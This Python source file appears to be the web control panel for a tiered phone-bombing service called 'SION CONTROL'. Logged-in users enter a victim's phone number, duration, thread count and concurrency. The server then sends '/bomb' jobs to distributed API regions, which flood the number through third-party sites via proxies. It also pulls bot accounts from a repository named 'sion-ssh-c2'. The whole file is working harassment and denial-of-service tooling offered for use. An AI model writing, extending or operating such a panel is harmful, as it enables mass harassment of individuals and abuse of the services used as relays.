from __future__ import annotations

import argparse
import asyncio
import html
import json
import os
import re
import secrets
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from urllib.parse import urlparse

import requests
from aiohttp import web

from bomber import DEFAULT_PROXIES as PROXIES, SENDERS
from ssh_common import normalize_accounts, verify_password


COOKIE = "sion_panel"
SESSION_TTL = 3600
BASE = Path(__file__).resolve().parent
GITHUB_OWNER = os.environ.get("GITHUB_OWNER", "unji2009").strip() or "unji2009"
REGION_CACHE: dict[str, object] = {"time": 0.0, "urls": []}
KEY_CACHE: dict[str, object] = {"time": 0.0, "value": ""}
JOBS: dict[str, str] = {}

LOGIN_HTML = """<!doctype html>
<html lang="ko">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>SION CONTROL</title>
<style>
:root { color-scheme: dark; --red:#ff4d63; --ink:#f5f6f8; --mut:#8d93a3; --line:#252938; --panel:#11131b; }
* { box-sizing:border-box; }
body { margin:0; min-height:100vh; display:grid; place-items:center; background:radial-gradient(circle at 15% 20%,#2a1020 0,transparent 38%),radial-gradient(circle at 85% 80%,#101c35 0,transparent 42%),#08090d; color:var(--ink); font-family:Inter,Segoe UI,Roboto,Helvetica,Arial,sans-serif; }
body::before { content:""; position:fixed; inset:0; background-image:linear-gradient(#ffffff08 1px,transparent 1px),linear-gradient(90deg,#ffffff08 1px,transparent 1px); background-size:48px 48px; mask-image:linear-gradient(to bottom,#000,transparent 75%); pointer-events:none; }
.card { position:relative; width:min(440px,92vw); padding:34px; border:1px solid #ffffff14; border-radius:22px; background:linear-gradient(160deg,#171923f2,#0c0e14f2); box-shadow:0 30px 90px #0009,0 0 0 1px #ff4d6310 inset; backdrop-filter:blur(18px); }
.card::after { content:""; position:absolute; left:34px; right:34px; top:0; height:2px; background:linear-gradient(90deg,transparent,var(--red),transparent); }
.brand { font-size:12px; letter-spacing:5px; color:var(--red); font-weight:700; }
h1 { margin:14px 0 8px; font-size:30px; letter-spacing:-1px; font-weight:750; }
p { margin:0 0 28px; color:var(--mut); font-size:14px; line-height:1.6; }
label { display:block; margin:18px 0 8px; color:#b7bccb; font-size:11px; letter-spacing:1.5px; font-weight:650; }
input { width:100%; padding:14px 15px; border:1px solid var(--line); border-radius:12px; background:#080a0f; color:var(--ink); font:inherit; outline:none; transition:border .2s,box-shadow .2s; }
input:focus { border-color:#ff4d6380; box-shadow:0 0 0 4px #ff4d6315; }
button { width:100%; margin-top:26px; padding:14px; border:0; border-radius:12px; background:linear-gradient(135deg,#ff4d63,#c51f3d); color:white; font:inherit; font-weight:700; letter-spacing:.5px; cursor:pointer; box-shadow:0 14px 30px #c51f3d33; }
button:hover { filter:brightness(1.08); }
.error { margin-bottom:18px; padding:11px 13px; border:1px solid #ff4d6333; border-radius:10px; background:#ff4d6310; color:#ff8997; font-size:13px; }
</style>
</head>
<body>
<form class="card" method="post" action="/login">
<div class="brand">SION CONTROL</div>
<h1>Launch panel</h1>
<p>웹 패널에서 실행과 상태를 관리합니다.</p>
__ERROR__
<label for="user">ID</label>
<input id="user" name="user" autocomplete="username" required>
<label for="password">PASSWORD</label>
<input id="password" name="password" type="password" autocomplete="current-password" required>
<button type="submit">SIGN IN</button>
</form>
</body>
</html>
"""

PANEL_HTML = """<!doctype html>
<html lang="ko">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>SION CONTROL</title>
<style>
:root { color-scheme:dark; --red:#ff4d63; --ok:#4ade80; --warn:#fbbf24; --bad:#f87171; --ink:#f5f6f8; --mut:#8d93a3; --line:#252938; --panel:#11131b; }
* { box-sizing:border-box; }
body { margin:0; min-height:100vh; background:radial-gradient(circle at 12% 8%,#2a1020 0,transparent 34%),radial-gradient(circle at 88% 92%,#101c35 0,transparent 38%),#08090d; color:var(--ink); font-family:Inter,Segoe UI,Roboto,Helvetica,Arial,sans-serif; }
body::before { content:""; position:fixed; inset:0; background-image:linear-gradient(#ffffff07 1px,transparent 1px),linear-gradient(90deg,#ffffff07 1px,transparent 1px); background-size:54px 54px; mask-image:linear-gradient(to bottom,#000,transparent 80%); pointer-events:none; }
.wrap { position:relative; max-width:1180px; margin:0 auto; padding:26px 22px 60px; }
.top { display:flex; align-items:center; justify-content:space-between; gap:16px; padding:18px 20px; border:1px solid #ffffff14; border-radius:18px; background:#0d0f15cc; backdrop-filter:blur(16px); }
.brand { font-size:12px; letter-spacing:5px; color:var(--red); font-weight:750; }
.who { display:flex; align-items:center; gap:14px; color:var(--mut); font-size:12px; }
.who b { color:var(--ink); font-weight:650; }
a.logout { color:#ff8997; text-decoration:none; border:1px solid #ff4d6333; padding:8px 12px; border-radius:9px; }
a.logout:hover { background:#ff4d6312; }
.hero { display:flex; align-items:flex-end; justify-content:space-between; gap:20px; margin:34px 2px 22px; }
.hero h1 { margin:0; font-size:38px; letter-spacing:-1.5px; font-weight:760; }
.hero p { margin:8px 0 0; color:var(--mut); font-size:14px; }
.pill { padding:9px 13px; border:1px solid #ffffff16; border-radius:999px; background:#ffffff08; color:#c7ccda; font-size:12px; }
.grid { display:grid; grid-template-columns:repeat(3,1fr); gap:14px; }
.card { border:1px solid #ffffff14; border-radius:20px; background:linear-gradient(160deg,#151823e8,#0d0f15e8); box-shadow:0 20px 60px #0006; overflow:hidden; }
.stat { padding:20px; }
.stat span { color:var(--mut); font-size:11px; letter-spacing:1.5px; font-weight:650; }
.stat strong { display:block; margin-top:10px; font-size:28px; letter-spacing:-1px; }
.stat small { display:block; margin-top:6px; color:var(--mut); font-size:12px; }
.main { display:grid; grid-template-columns:380px 1fr; gap:14px; margin-top:14px; }
.section { padding:24px; }
.section h2 { margin:0 0 20px; font-size:15px; letter-spacing:.5px; }
.field { margin-bottom:16px; }
.field label { display:block; margin-bottom:8px; color:#aeb4c3; font-size:11px; letter-spacing:1.2px; font-weight:650; }
.field input, .field select { width:100%; padding:12px 13px; border:1px solid var(--line); border-radius:11px; background:#080a0f; color:var(--ink); font:inherit; outline:none; }
.field input:focus, .field select:focus { border-color:#ff4d6380; box-shadow:0 0 0 4px #ff4d6315; }
.row { display:grid; grid-template-columns:1fr 1fr; gap:12px; }
.actions { display:flex; gap:10px; margin-top:22px; }
button { border:0; border-radius:11px; padding:12px 16px; font:inherit; font-weight:700; cursor:pointer; }
.primary { flex:1; color:white; background:linear-gradient(135deg,#ff4d63,#c51f3d); box-shadow:0 12px 28px #c51f3d30; }
.ghost { color:#d7dbe6; background:#ffffff0d; border:1px solid #ffffff14; }
button:hover { filter:brightness(1.08); }
button:disabled { opacity:.5; cursor:default; filter:none; }
table { width:100%; border-collapse:collapse; font-size:13px; }
th { text-align:left; padding:10px 12px; color:var(--mut); font-size:10px; letter-spacing:1.3px; border-bottom:1px solid var(--line); }
td { padding:12px; border-bottom:1px solid #ffffff0d; color:#dce0ea; }
tr:last-child td { border-bottom:0; }
.dot { display:inline-block; width:7px; height:7px; margin-right:8px; border-radius:50%; background:var(--mut); }
.dot.running { background:var(--ok); box-shadow:0 0 12px #4ade8088; }
.dot.done { background:#60a5fa; }
.dot.stopped { background:var(--warn); }
.dot.error { background:var(--bad); }
.mini { padding:6px 10px; border-radius:8px; font-size:11px; }
.graph { width:100%; height:130px; margin-top:10px; border:1px solid #ffffff10; border-radius:12px; background:#080a0f; }
.graph-head { display:flex; justify-content:space-between; align-items:baseline; gap:10px; }
.graph-head span:last-child { color:var(--ok); font-size:12px; }
.empty { padding:42px 10px; text-align:center; color:var(--mut); font-size:13px; }
.toast { position:fixed; right:24px; bottom:24px; max-width:360px; padding:13px 16px; border:1px solid #ffffff18; border-radius:12px; background:#151823f2; color:var(--ink); font-size:13px; box-shadow:0 18px 50px #0008; opacity:0; transform:translateY(10px); pointer-events:none; transition:.25s; }
.toast.show { opacity:1; transform:none; }
@media (max-width:900px) { .grid { grid-template-columns:1fr; } .main { grid-template-columns:1fr; } .hero h1 { font-size:30px; } }
</style>
</head>
<body>
<div class="wrap">
<div class="top">
<div class="brand">SION CONTROL</div>
<div class="who"><span>SIGNED IN AS <b>__USER__</b></span><a class="logout" href="/logout">SIGN OUT</a></div>
</div>
<div class="hero">
<div><h1>Launch console</h1><p>대기 중인 리전에 요청을 분배하고 실행 상태를 실시간으로 확인합니다.</p></div>
<div class="pill" id="regionPill">REGIONS -/-</div>
</div>
<div class="grid">
<div class="card stat"><span>ACTIVE REGIONS</span><strong id="activeRegions">0</strong><small id="activeDetail">확인 중</small></div>
<div class="card stat"><span>RUNNING JOBS</span><strong id="runningJobs">0</strong><small>현재 실행 중인 작업</small></div>
<div class="card stat"><span>API STATUS</span><strong id="apiStatus">CHECKING</strong><small>가장 여유로운 리전 우선</small></div>
</div>
<div class="card section">
<div class="graph-head"><h2>SENDING RATE</h2><span id="rateLabel">0 / s</span>
</div>
<canvas id="graph" width="1100" height="130"></canvas>
</div>
<div class="main">
<div class="card section">
<h2>NEW REQUEST</h2>
<div class="field"><label for="phone">PHONE NUMBER</label><input id="phone" inputmode="numeric" placeholder="숫자만 입력" required></div>
<div class="row">
<div class="field"><label for="seconds">SECONDS</label><input id="seconds" type="number" value="60" min="1" max="3600"></div>
<div class="field"><label for="threads">THREADS</label><input id="threads" type="number" value="32" min="1" max="512"></div>
<div class="field"><label for="cons">CONS <span id="planLabel"></span></label><input id="cons" type="number" value="1" min="1" max="20"></div>
</div>
<div class="field"><label for="sites">SITES</label><select id="sites"><option value="">ALL</option>__SITES__</select></div>
<div class="field"><label for="proxy">PROXY</label><select id="proxy"><option value="">ALL PROXIES</option>__PROXIES__</select></div>
<div class="actions"><button class="primary" id="launch">LAUNCH</button><button class="ghost" id="stopAll">STOP ALL</button></div>
</div>
<div class="card section">
<h2>JOBS</h2>
<div id="jobs"><div class="empty">아직 실행 기록이 없습니다.</div></div>
</div>
</div>
</div>
<div class="toast" id="toast"></div>
<script>
const $ = id => document.getElementById(id);
const rateHistory = Array(48).fill(0);
const jobOk = new Map();
let lastSample = Date.now();
let smoothRate = 0;
function drawGraph() {
  const canvas = $('graph');
  const ctx = canvas.getContext('2d');
  const w = canvas.width;
  const h = canvas.height;
  const sorted = [...rateHistory].sort((a, b) => a - b);
  const peak = sorted[Math.floor(sorted.length * 0.9)] || 0;
  const max = Math.max(10, peak * 1.25);
  ctx.clearRect(0, 0, w, h);
  ctx.strokeStyle = '#ffffff12';
  ctx.lineWidth = 1;
  for (let i = 1; i < 4; i++) {
    ctx.beginPath();
    ctx.moveTo(0, h * i / 4);
    ctx.lineTo(w, h * i / 4);
    ctx.stroke();
  }
  const points = rateHistory.map((value, index) => [
    index * w / (rateHistory.length - 1),
    h - Math.min(1, value / max) * (h - 12) - 6,
  ]);
  const line = new Path2D();
  line.moveTo(points[0][0], points[0][1]);
  for (let i = 1; i < points.length - 1; i++) {
    const midX = (points[i][0] + points[i + 1][0]) / 2;
    const midY = (points[i][1] + points[i + 1][1]) / 2;
    line.quadraticCurveTo(points[i][0], points[i][1], midX, midY);
  }
  line.lineTo(points[points.length - 1][0], points[points.length - 1][1]);
  const area = new Path2D(line);
  area.lineTo(w, h);
  area.lineTo(0, h);
  area.closePath();
  const fill = ctx.createLinearGradient(0, 0, 0, h);
  fill.addColorStop(0, '#ff4d6355');
  fill.addColorStop(1, '#ff4d6300');
  ctx.fillStyle = fill;
  ctx.fill(area);
  ctx.strokeStyle = '#ff4d63';
  ctx.lineWidth = 2;
  ctx.stroke(line);
}
function sampleRate(jobs) {
  const now = Date.now();
  const elapsed = Math.max(0.5, Math.min(5, (now - lastSample) / 1000));
  lastSample = now;
  let delta = 0;
  const ids = new Set();
  (jobs || []).forEach(job => {
    ids.add(job.id);
    const value = Number(job.ok || 0);
    const previous = jobOk.has(job.id) ? jobOk.get(job.id) : value;
    if (value >= previous) delta += value - previous;
    jobOk.set(job.id, value);
  });
  for (const id of jobOk.keys()) if (!ids.has(id)) jobOk.delete(id);
  const raw = delta / elapsed;
  smoothRate = smoothRate * 0.65 + raw * 0.35;
  rateHistory.push(smoothRate);
  rateHistory.shift();
  $('rateLabel').textContent = `${Math.round(smoothRate)} / s`;
  drawGraph();
}
async function loadLimits() {
  const data = await requestJson('/api/limits');
  if (data.max_seconds) $('seconds').max = data.max_seconds;
  if (data.threads) $('threads').max = data.threads;
  if (data.concurrent) {
    $('cons').max = data.concurrent;
    if (Number($('cons').value) > data.concurrent) $('cons').value = data.concurrent;
  }
  $('planLabel').textContent = data.tier ? `(${data.tier} MAX ${data.concurrent || 1})` : '';
}
async function loadProxies() {
  const data = await requestJson('/api/proxies');
  const select = $('proxy');
  select.innerHTML = '<option value="">ALL PROXIES</option>' + (data.proxies || []).map(proxy => `<option value="${proxy.replace(/"/g, '&quot;')}">${proxy.replace(/</g, '&lt;')}</option>`).join('');
}
function toast(message) {
  const el = $('toast');
  el.textContent = message;
  el.classList.add('show');
  clearTimeout(el._timer);
  el._timer = setTimeout(() => el.classList.remove('show'), 2800);
}
function label(status) {
  return ({running:'실행 중',done:'완료',stopped:'중지됨',error:'오류'})[status] || status || '대기';
}
async function requestJson(path, options) {
  const response = await fetch(path, options);
  const data = await response.json();
  if (!response.ok || data.ok === false) throw new Error(data.error || '요청이 실패했습니다.');
  return data;
}
async function loadOverview() {
  const data = await requestJson('/api/overview');
  $('activeRegions').textContent = data.active;
  $('regionPill').textContent = `REGIONS ${data.active}/${data.total}`;
  $('activeDetail').textContent = data.active ? `${data.best} 가장 여유` : '사용 가능한 리전 없음';
  $('apiStatus').textContent = data.active ? 'READY' : 'OFFLINE';
  $('apiStatus').style.color = data.active ? 'var(--ok)' : 'var(--bad)';
}
async function loadJobs() {
  const data = await requestJson('/api/jobs');
  const jobs = data.jobs || [];
  $('runningJobs').textContent = jobs.filter(job => job.status === 'running').length;
  sampleRate(jobs);
  if (!jobs.length) {
    $('jobs').innerHTML = '<div class="empty">아직 실행 기록이 없습니다.</div>';
    return;
  }
  $('jobs').innerHTML = `<table><thead><tr><th>STATUS</th><th>REGION</th><th>TARGET</th><th>OK</th><th>FAIL</th><th>LEFT</th><th></th></tr></thead><tbody>${jobs.map(job => `
    <tr>
      <td><span class="dot ${job.status || ''}"></span>${label(job.status)}</td>
      <td>${job.region || '-'}</td>
      <td>${job.phone || job.id}</td>
      <td>${job.ok || 0}</td>
      <td>${job.fail || 0}</td>
      <td>${job.remaining ?? 0}s</td>
      <td><button class="ghost mini" data-stop="${job.id}">STOP</button></td>
    </tr>`).join('')}</tbody></table>`;
  document.querySelectorAll('[data-stop]').forEach(button => {
    button.addEventListener('click', async () => {
      try {
        await requestJson('/api/stop', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({id:button.dataset.stop})});
        toast('작업을 중지했습니다.');
        await loadJobs();
      } catch (error) { toast(error.message); }
    });
  });
}
$('launch').addEventListener('click', async () => {
  const button = $('launch');
  button.disabled = true;
  try {
    const payload = {
      phone: $('phone').value.trim(),
      seconds: Number($('seconds').value || 0),
      threads: Number($('threads').value || 0),
      cons: Number($('cons').value || 1),
      sites: $('sites').value,
      proxy: $('proxy').value
    };
    const data = await requestJson('/api/start', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(payload)});
    toast(`요청 시작 ${(data.ids || [data.id]).length}건 / ${data.region}`);
    await Promise.all([loadOverview(), loadJobs()]);
  } catch (error) { toast(error.message); }
  finally { button.disabled = false; }
});
$('stopAll').addEventListener('click', async () => {
  try {
    await requestJson('/api/stop', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({all:true})});
    toast('모든 작업을 중지했습니다.');
    await loadJobs();
  } catch (error) { toast(error.message); }
});
loadOverview().catch(error => toast(error.message));
loadLimits().catch(error => toast(error.message));
loadProxies().catch(error => toast(error.message));
loadJobs().catch(error => toast(error.message));
setInterval(() => { loadOverview().catch(() => {}); loadJobs().catch(() => {}); }, 2000);
</script>
</body>
</html>
"""


def parse_args():
    parser = argparse.ArgumentParser(description="SION web control panel")
    parser.add_argument("--host", default=os.environ.get("HOST") or os.environ.get("SION_WEB_HOST") or "0.0.0.0")
    parser.add_argument("--port", type=int, default=int(os.environ.get("PORT") or "8080"))
    return parser.parse_args()


def load_bot_accounts():
    raw = github_file(f"{GITHUB_OWNER}/sion-ssh-c2", "bot_db.json")
    if not raw:
        try:
            raw = (BASE / "bot_db.json").read_text(encoding="utf-8")
        except OSError:
            return []
    try:
        data = json.loads(raw)
    except ValueError:
        return []
    accounts = data.get("ssh_accounts", []) if isinstance(data, dict) else data
    return normalize_accounts(json.dumps(accounts, ensure_ascii=False))


def tier_limits():
    try:
        data = json.loads((BASE / "tier_config.json").read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}
    roles = data.get("roles", {}) if isinstance(data, dict) else {}
    return roles if isinstance(roles, dict) else {}


def cleanup_sessions():
    now = time.monotonic()
    for token, session in list(SESSIONS.items()):
        if session["expires"] <= now:
            SESSIONS.pop(token, None)


def valid_session(request):
    cleanup_sessions()
    token = str(request.cookies.get(COOKIE) or "")
    session = SESSIONS.get(token)
    if not session or session["expires"] <= time.monotonic():
        return None, ""
    return session, token


def github_token():
    return str(os.environ.get("REPO_PAT") or os.environ.get("GH_TOKEN") or "").strip()


def github_headers():
    headers = {"Accept": "application/vnd.github+json", "X-GitHub-Api-Version": "2022-11-28"}
    token = github_token()
    if token:
        headers["Authorization"] = f"Bearer {token}"
    return headers


def github_file(repo, path):
    headers = github_headers()
    headers["Accept"] = "application/vnd.github.raw"
    try:
        response = requests.get(
            f"https://api.github.com/repos/{repo}/contents/{path}",
            headers=headers,
            timeout=8,
        )
    except requests.RequestException:
        return ""
    return response.text.strip() if response.status_code == 200 else ""


def github_variable(repo, name):
    try:
        response = requests.get(
            f"https://api.github.com/repos/{repo}/actions/variables/{name}",
            headers=github_headers(),
            timeout=8,
        )
    except requests.RequestException:
        return ""
    if response.status_code != 200:
        return ""
    try:
        return str(response.json().get("value") or "").strip()
    except ValueError:
        return ""


def api_repos():
    raw = str(os.environ.get("SION_API_REPOS") or "").strip()
    if raw:
        return [item.strip() for item in raw.split(",") if item.strip()]
    return [f"{GITHUB_OWNER}/sion-api-{index}" for index in range(1, 16)]


def region_urls():
    now = time.monotonic()
    cached = list(REGION_CACHE.get("urls") or [])
    if cached and now - float(REGION_CACHE.get("time") or 0.0) < 45:
        return cached
    urls = []
    fallback = str(os.environ.get("SION_API_URL") or "").strip().rstrip("/")
    if fallback.startswith("https://"):
        urls.append(fallback)
    for repo in api_repos():
        url = github_variable(repo, "SION_API_URL") or github_file(repo, "api_url.txt")
        url = str(url).strip().rstrip("/")
        if url.startswith("https://") and not url.startswith("FILL"):
            urls.append(url)
    urls = list(dict.fromkeys(urls))
    REGION_CACHE["time"] = now
    REGION_CACHE["urls"] = urls
    return urls


def region_active(url):
    try:
        response = requests.get(f"{url}/health", timeout=6)
        if response.status_code != 200:
            return 999
        return int(response.json().get("active", 0))
    except (requests.RequestException, ValueError, TypeError):
        return 999


def region_statuses(urls):
    if not urls:
        return []
    with ThreadPoolExecutor(max_workers=min(16, len(urls))) as executor:
        futures = {executor.submit(region_active, url): url for url in urls}
        output = [(futures[future], future.result()) for future in futures]
    return sorted(output, key=lambda item: (item[1], item[0]))


def choose_region():
    statuses = region_statuses(region_urls())
    if not statuses or statuses[0][1] >= 999:
        raise RuntimeError("사용 가능한 API 리전이 없습니다.")
    return statuses[0][0]


def api_key():
    now = time.monotonic()
    cached = str(KEY_CACHE.get("value") or "")
    if cached and now - float(KEY_CACHE.get("time") or 0.0) < 30:
        return cached
    value = str(os.environ.get("SION_API_KEY") or "").strip()
    if not value:
        value = github_file(f"{GITHUB_OWNER}/assadadsasdasd", "api_key.txt")
    if not value:
        try:
            value = (BASE / "api_key.txt").read_text(encoding="utf-8").strip()
        except OSError:
            value = ""
    KEY_CACHE["time"] = now
    KEY_CACHE["value"] = value
    return value


def call_api(method, path, payload=None, region=None):
    base = region or choose_region()
    key = api_key()
    if not key:
        raise RuntimeError("API 키가 없습니다.")
    try:
        response = requests.request(
            method,
            f"{base.rstrip('/')}{path}",
            headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"},
            json=payload,
            timeout=20,
        )
    except requests.RequestException as exc:
        raise RuntimeError(f"API 연결 실패: {type(exc).__name__}") from exc
    if response.status_code >= 400:
        raise RuntimeError(f"API 오류 {response.status_code}: {response.text[:120]}")
    try:
        return base, response.json()
    except ValueError as exc:
        raise RuntimeError("API 응답이 올바르지 않습니다.") from exc


def api_error(message, status=400):
    return web.json_response({"ok": False, "error": str(message)}, status=status)


def require_session(request):
    session, _ = valid_session(request)
    return session


async def index(request):
    message = ""
    if request.query.get("error"):
        message = '<div class="error">ID 또는 비밀번호가 틀렸습니다.</div>'
    return web.Response(text=LOGIN_HTML.replace("__ERROR__", message), content_type="text/html")


async def login(request):
    form = await request.post()
    user = str(form.get("user") or "").strip().lower()
    password = str(form.get("password") or "")
    account = next((item for item in load_bot_accounts() if item["user"] == user), None)
    if not account or not verify_password(password, account["salt"], account["hash"]):
        raise web.HTTPSeeOther("/?error=1")
    token = secrets.token_urlsafe(32)
    SESSIONS[token] = {"user": user, "expires": time.monotonic() + SESSION_TTL}
    response = web.HTTPSeeOther("/panel")
    response.set_cookie(
        COOKIE,
        token,
        httponly=True,
        samesite="Lax",
        secure=request.url.scheme == "https",
        max_age=SESSION_TTL,
    )
    raise response


async def panel(request):
    session = require_session(request)
    if not session:
        raise web.HTTPSeeOther("/")
    site_options = "".join(f'<option value="{html.escape(str(site))}">{html.escape(str(site))}</option>' for site in SENDERS)
    proxy_labels = [f"{proxy.host}:{proxy.port}" for proxy in PROXIES]
    proxy_options = "".join(
        f'<option value="{html.escape(label)}">{html.escape(label)}</option>'
        for label in proxy_labels
    )
    body = (
        PANEL_HTML
        .replace("__USER__", html.escape(session["user"]))
        .replace("__SITES__", site_options)
        .replace("__PROXIES__", proxy_options)
    )
    return web.Response(text=body, content_type="text/html")


async def logout(request):
    _, token = valid_session(request)
    if token:
        SESSIONS.pop(token, None)
    response = web.HTTPSeeOther("/")
    response.del_cookie(COOKIE)
    raise response


async def api_overview(request):
    if not require_session(request):
        return api_error("Unauthorized", 401)
    urls = await asyncio.to_thread(region_urls)
    statuses = await asyncio.to_thread(region_statuses, urls)
    active = [item for item in statuses if item[1] < 999]
    best = urlparse(active[0][0]).hostname if active else "-"
    return web.json_response({
        "ok": True,
        "total": len(urls),
        "active": len(active),
        "best": best,
        "regions": [{"host": urlparse(url).hostname, "active": active} for url, active in statuses],
    })


async def api_limits(request):
    session = require_session(request)
    if not session:
        return api_error("Unauthorized", 401)
    account = next(
        (item for item in load_bot_accounts() if item["user"] == session["user"]), None
    )
    if not account:
        return api_error("웹 계정을 찾을 수 없습니다.")
    tier = str(account.get("tier") or "FREE").upper()
    limits = tier_limits().get(tier, {})
    return web.json_response({
        "ok": True,
        "tier": tier,
        "max_seconds": int(limits.get("max_seconds", 0)),
        "threads": int(limits.get("threads", 0)),
        "concurrent": int(limits.get("concurrent", 0)),
    })


async def api_proxies(request):
    if not require_session(request):
        return api_error("Unauthorized", 401)
    return web.json_response({
        "ok": True,
        "proxies": [f"{proxy.host}:{proxy.port}" for proxy in PROXIES],
    })


async def api_start(request):
    session = require_session(request)
    if not session:
        return api_error("Unauthorized", 401)
    account = next(
        (item for item in load_bot_accounts() if item["user"] == session["user"]), None
    )
    if not account:
        return api_error("웹 계정을 찾을 수 없습니다.")
    tier = str(account.get("tier") or "FREE").upper()
    limits = tier_limits().get(tier, {})
    try:
        data = await request.json()
    except (ValueError, TypeError):
        return api_error("잘못된 요청입니다.")
    if not isinstance(data, dict):
        return api_error("잘못된 요청입니다.")
    phone = re.sub(r"\D", "", str(data.get("phone") or ""))
    sites = str(data.get("sites") or "").strip()
    proxy = str(data.get("proxy") or "").strip()
    try:
        seconds = int(data.get("seconds") or 0)
        threads = int(data.get("threads") or 0)
        cons = int(data.get("cons") or 1)
    except (TypeError, ValueError):
        return api_error("초, 스레드, CONS는 숫자여야 합니다.")
    if len(phone) not in (10, 11):
        return api_error("전화번호는 10자리 또는 11자리여야 합니다.")
    if not 1 <= seconds <= 3600:
        return api_error("초는 1에서 3600 사이여야 합니다.")
    if not 1 <= threads <= 512:
        return api_error("스레드는 1에서 512 사이여야 합니다.")
    if not 1 <= cons <= 20:
        return api_error("CONS는 1에서 20 사이여야 합니다.")
    if limits:
        seconds = min(seconds, int(limits.get("max_seconds", seconds)))
        threads = min(threads, int(limits.get("threads", threads)))
        cons = min(cons, int(limits.get("concurrent", cons)))
    ids = []
    regions = []
    try:
        for _ in range(cons):
            base, result = await asyncio.to_thread(
                call_api,
                "POST",
                "/bomb",
                {"phone": phone, "seconds": seconds, "threads": threads, "sites": sites, "proxy": proxy},
            )
            job_id = str(result.get("id") or "") if isinstance(result, dict) else ""
            if job_id:
                JOBS[job_id] = base
                ids.append(job_id)
                regions.append(urlparse(base).hostname)
    except RuntimeError as exc:
        return api_error(exc)
    if not ids:
        return api_error("작업 ID를 받지 못했습니다.")
    return web.json_response({
        "ok": True,
        "id": ids[0],
        "ids": ids,
        "region": regions[0],
        "regions": regions,
    })


async def api_jobs(request):
    if not require_session(request):
        return api_error("Unauthorized", 401)
    jobs = []
    for job_id, region in list(JOBS.items()):
        try:
            _, data = await asyncio.to_thread(call_api, "GET", f"/jobs/{job_id}", None, region)
            if isinstance(data, dict):
                data["region"] = urlparse(region).hostname
                jobs.append(data)
        except RuntimeError:
            jobs.append({"id": job_id, "region": urlparse(region).hostname, "status": "error"})
    jobs.sort(key=lambda item: str(item.get("id") or ""), reverse=True)
    return web.json_response({"ok": True, "jobs": jobs})


async def api_stop(request):
    if not require_session(request):
        return api_error("Unauthorized", 401)
    try:
        data = await request.json()
    except (ValueError, TypeError):
        return api_error("잘못된 요청입니다.")
    if not isinstance(data, dict):
        return api_error("잘못된 요청입니다.")
    job_id = str(data.get("id") or "").strip()
    stop_all = data.get("all") is True
    if stop_all:
        regions = list(dict.fromkeys(list(JOBS.values()) + await asyncio.to_thread(region_urls)))
        payload = {"all": True}
    elif job_id:
        regions = [JOBS[job_id]] if job_id in JOBS else list(dict.fromkeys(list(JOBS.values()) + await asyncio.to_thread(region_urls)))
        payload = {"id": job_id}
    else:
        return api_error("작업 ID가 필요합니다.")
    stopped = []
    errors = []
    for region in regions:
        try:
            _, result = await asyncio.to_thread(call_api, "POST", "/stop", payload, region)
            names = result.get("stopping", []) if isinstance(result, dict) else []
            if names:
                stopped.extend(names)
        except RuntimeError as exc:
            errors.append(str(exc))
    if errors and not stopped:
        return api_error(errors[0])
    for name in stopped:
        JOBS.pop(name, None)
    return web.json_response({"ok": True, "stopped": stopped, "errors": errors})


SESSIONS: dict[str, dict] = {}


def build_app(args):
    app = web.Application()
    app.router.add_get("/", index)
    app.router.add_post("/login", login)
    app.router.add_get("/panel", panel)
    app.router.add_get("/logout", logout)
    app.router.add_get("/api/overview", api_overview)
    app.router.add_get("/api/limits", api_limits)
    app.router.add_get("/api/proxies", api_proxies)
    app.router.add_post("/api/start", api_start)
    app.router.add_get("/api/jobs", api_jobs)
    app.router.add_post("/api/stop", api_stop)
    return app


def main():
    args = parse_args()
    web.run_app(build_app(args), host=args.host, port=args.port)


if __name__ == "__main__":
    main()
